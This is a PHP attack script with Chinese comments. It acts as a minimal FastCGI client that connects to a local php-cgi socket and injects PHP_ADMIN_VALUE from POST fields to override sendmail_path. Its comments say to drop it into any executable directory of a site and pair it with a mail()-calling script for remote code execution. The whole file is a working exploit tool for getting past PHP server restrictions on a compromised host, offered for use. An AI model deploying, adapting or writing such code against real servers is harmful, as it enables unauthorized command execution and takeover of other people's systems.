<?php
// 最小 FastCGI 客户端 —— 连 /tmp/php-cgi-54.sock，用 PHP_ADMIN_VALUE 覆写 sendmail_path
// 部署到站内任意可执行目录，POST 三个字段：sock / pa(base64) / script
// 依赖：站内另有一个会调用 mail() 的 php（见 references/fcgi-mail-rce.md）
header('Content-Type: text/plain');

$sock   = isset($_POST['sock'])   ? $_POST['sock']              : 'unix:///tmp/php-cgi-54.sock';
$pa     = isset($_POST['pa'])     ? base64_decode($_POST['pa']) : '';
$script = isset($_POST['script']) ? $_POST['script']            : '/tmp/x.php';

function rec($type, $content) {
    $len = strlen($content);
    $pad = (8 - ($len % 8)) % 8;
    return chr(1) . chr($type) . "\x00\x01" . pack('n', $len)
         . chr($pad) . "\x00" . $content . str_repeat("\x00", $pad);
}

function nvpair($k, $v) {
    $kl = strlen($k); $vl = strlen($v);
    $o  = ($kl < 128) ? chr($kl) : chr(0x80) . pack('N', $kl);
    $o .= ($vl < 128) ? chr($vl) : chr(0x80) . pack('N', $vl);
    return $o . $k . $v;
}

$pairs = array(
    'GATEWAY_INTERFACE' => 'FastCGI/1.0',
    'REQUEST_METHOD'    => 'GET',
    'SCRIPT_FILENAME'   => $script,
    'SCRIPT_NAME'       => '/' . basename($script),
    'REQUEST_URI'       => '/' . basename($script),
    'DOCUMENT_ROOT'     => dirname($script),
    'SERVER_PROTOCOL'   => 'HTTP/1.1',
    'SERVER_SOFTWARE'   => 'nginx',
    'REMOTE_ADDR'       => '127.0.0.1',
    'SERVER_NAME'       => 'localhost',
    'SERVER_PORT'       => '80',
    'QUERY_STRING'      => '',
    'CONTENT_LENGTH'    => '0',
    'PHP_ADMIN_VALUE'   => $pa,
);

$params = '';
foreach ($pairs as $k => $v) { $params .= nvpair($k, $v); }

$begin = pack('n', 1) . "\x00" . str_repeat("\x00", 5);   // ← 漏了这段就是 RECV=0
$req   = rec(1, $begin) . rec(4, $params) . rec(4, '') . rec(5, '');

$s = @stream_socket_client($sock, $errno, $errstr, 10);
if (!$s) { echo "CONN_FAIL $errno $errstr\n"; exit; }
stream_set_blocking($s, true);
stream_set_timeout($s, 20);

echo "REQ_SENT=" . fwrite($s, $req) . '/' . strlen($req) . "\n";

$all = '';
while (true) {
    $chunk = fread($s, 8192);
    if ($chunk === false || $chunk === '') {        // ← 空读不是 EOF
        if (feof($s)) break;
        $meta = stream_get_meta_data($s);
        if ($meta['timed_out']) break;
        usleep(10000);
        continue;
    }
    $all .= $chunk;
    if (strlen($all) > 2000000) break;
}
fclose($s);

echo "RAW_LEN=" . strlen($all) . "\n";

$out = ''; $off = 0; $n = strlen($all); $recs = 0;
while ($off + 8 <= $n) {
    $type = ord($all[$off + 1]);
    $un   = unpack('n', substr($all, $off + 4, 2));
    $clen = $un[1];
    $padl = ord($all[$off + 6]);
    $data = substr($all, $off + 8, $clen);
    $off += 8 + $clen + $padl;
    $recs++;
    if ($type == 6) { $out .= $data; }
    if ($type == 7) { $out .= "[STDERR] " . $data; }
}
echo "RECORDS=$recs\n";
echo "OUT=" . $out . "\n";
